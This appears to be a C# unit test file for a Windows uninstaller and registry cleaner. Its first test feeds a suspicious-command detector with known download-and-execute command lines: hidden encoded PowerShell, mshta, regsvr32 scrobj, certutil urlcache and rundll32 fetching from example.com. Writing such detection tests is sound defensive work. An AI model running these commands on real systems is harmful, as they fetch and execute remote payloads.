using System.Runtime.Versioning;
using Microsoft.Win32;
using UltraUninstaller.Core.Models;
using UltraUninstaller.Core.Services;

namespace UltraUninstaller.Tests;

[SupportedOSPlatform("windows")]
public class ServiceParsingAndSafetyTests
{
    [Theory]
    [InlineData(@"powershell.exe -NoP -NonI -W Hidden -enc SQBFAFgA", true)]
    [InlineData(@"powershell.exe -EncodedCommand ZQBjAGgAbwA=", true)]
    [InlineData(@"mshta.exe https://example.com/payload.hta", true)]
    [InlineData(@"regsvr32.exe /s /n /u /i:https://example.com/file.sct scrobj.dll", true)]
    [InlineData(@"certutil.exe -urlcache -split -f https://example.com/a.exe", true)]
    [InlineData(@"rundll32.exe https://example.com/test", true)]
    [InlineData(@"C:\Program Files\AudioTool\powershell-encoder.exe --quiet", false)]
    [InlineData(@"powershell.exe -File C:\Scripts\backup.ps1", false)]
    [InlineData(@"C:\Program Files\MyApp\certutil-helper.exe", false)]
    public void RegistryCleaner_SuspiciousCommandPattern_DistinguishesFlagsFromSubstrings(string cmd, bool expectedMatch)
    {
        var label = RegistryCleanerService.MatchSuspiciousCommandLabel(cmd);
        Assert.Equal(expectedMatch, label is not null);
    }

    [Theory]
    [InlineData(@"HKEY_CURRENT_USER\Software\Foo", RegistryHive.CurrentUser, @"Software\Foo")]
    [InlineData(@"HKCU\Software\Foo", RegistryHive.CurrentUser, @"Software\Foo")]
    [InlineData(@"HKLM\SOFTWARE\Microsoft", RegistryHive.LocalMachine, @"SOFTWARE\Microsoft")]
    [InlineData(@"HKEY_CLASSES_ROOT", RegistryHive.ClassesRoot, "")]
    public void RegistryBrowser_TryParsePath_ParsesValidPaths(string input, RegistryHive expectedHive, string expectedSubPath)
    {
        var ok = RegistryBrowserService.TryParsePath(input, out var hive, out var subPath);
        Assert.True(ok);
        Assert.Equal(expectedHive, hive);
        Assert.Equal(expectedSubPath, subPath);
    }

    [Theory]
    [InlineData("")]
    [InlineData("   ")]
    [InlineData(@"NOT_A_HIVE\Software")]
    public void RegistryBrowser_TryParsePath_RejectsInvalidPaths(string input)
    {
        Assert.False(RegistryBrowserService.TryParsePath(input, out _, out _));
    }

    [Fact]
    public void StartupManager_ParseBulkScheduledTasksXml_DetectsEnabledAndDisabledLogonTasks()
    {
        const string xml = """
            <Tasks>
              <Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
                <RegistrationInfo>
                  <Author>Contoso</Author>
                  <Description>Runs updater at logon</Description>
                  <URI>\Contoso\Updater</URI>
                </RegistrationInfo>
                <Triggers>
                  <TimeTrigger><Enabled>false</Enabled></TimeTrigger>
                  <LogonTrigger><Enabled>true</Enabled></LogonTrigger>
                </Triggers>
                <Settings><Enabled>true</Enabled></Settings>
                <Actions><Exec><Command>"C:\Program Files\Contoso\updater.exe"</Command></Exec></Actions>
              </Task>
              <Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
                <RegistrationInfo>
                  <URI>\Contoso\DisabledTask</URI>
                </RegistrationInfo>
                <Triggers>
                  <LogonTrigger />
                </Triggers>
                <Settings><Enabled>false</Enabled></Settings>
                <Actions><Exec><Command>C:\Contoso\off.exe</Command></Exec></Actions>
              </Task>
              <Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
                <RegistrationInfo><URI>\Contoso\BootOnly</URI></RegistrationInfo>
                <Triggers><BootTrigger /></Triggers>
                <Settings><Enabled>true</Enabled></Settings>
                <Actions><Exec><Command>C:\Contoso\boot.exe</Command></Exec></Actions>
              </Task>
            </Tasks>
            """;

        var items = StartupManagerService.ParseBulkScheduledTasksXml(xml);

        Assert.NotNull(items);
        Assert.Equal(2, items.Count);

        var updater = Assert.Single(items, i => i.Identifier == @"\Contoso\Updater");
        Assert.True(updater.IsEnabled);
        Assert.Equal("Contoso", updater.Publisher);
        Assert.Equal(@"C:\Program Files\Contoso\updater.exe", updater.FilePath);

        var disabled = Assert.Single(items, i => i.Identifier == @"\Contoso\DisabledTask");
        Assert.False(disabled.IsEnabled);
    }

    [Fact]
    public void InstalledAppScanner_ParseMsixJson_ParsesPackages()
    {
        const string json = """
            [
              {
                "Name": "Example Store App",
                "PackageFullName": "Example.App_1.0.0.0_x64__abc123",
                "Publisher": "Example Corp",
                "Version": "1.0.0.0",
                "InstallLocation": "C:\\Program Files\\WindowsApps\\Example.App_1.0.0.0_x64__abc123"
              }
            ]
            """;

        var apps = InstalledAppScanner.ParseMsixJson(json);
        var app = Assert.Single(apps);
        Assert.Equal(InstallerKind.Msix, app.DetectedInstallerKind);
        Assert.Equal("Example Store App", app.DisplayName);
        Assert.Equal("Example.App_1.0.0.0_x64__abc123", app.RegistryKeyName);
    }

    [Fact]
    public void SafeFileOperations_DeletesDirectoryWithReadOnlyFiles()
    {
        var tempRoot = Path.Combine(Path.GetTempPath(), "UltraUninstallerTest_" + Guid.NewGuid().ToString("N"));
        var subDir = Path.Combine(tempRoot, "sub");
        Directory.CreateDirectory(subDir);
        var roFile = Path.Combine(subDir, "readonly.txt");
        File.WriteAllText(roFile, "test");
        File.SetAttributes(roFile, FileAttributes.ReadOnly);

        SafeFileOperations.DeleteDirectorySafely(tempRoot);

        Assert.False(Directory.Exists(tempRoot));
    }

    [Fact]
    public void BackupService_ListsAndDeletesBackups()
    {
        var tempBackupDir = Path.Combine(Path.GetTempPath(), "UltraBackupTest_" + Guid.NewGuid().ToString("N"));
        Directory.CreateDirectory(tempBackupDir);
        try
        {
            var regFile = Path.Combine(tempBackupDir, "test_20261129_120000_001.reg");
            File.WriteAllText(regFile, "Windows Registry Editor Version 5.00");

            var service = new BackupService(tempBackupDir);
            var list = service.ListBackups();

            var entry = Assert.Single(list);
            Assert.Equal(BackupKind.RegistryFile, entry.Kind);
            Assert.True(service.DeleteBackup(entry.FullPath, out var error));
            Assert.Null(error);
            Assert.Empty(service.ListBackups());
        }
        finally
        {
            if (Directory.Exists(tempBackupDir))
                Directory.Delete(tempBackupDir, recursive: true);
        }
    }
}
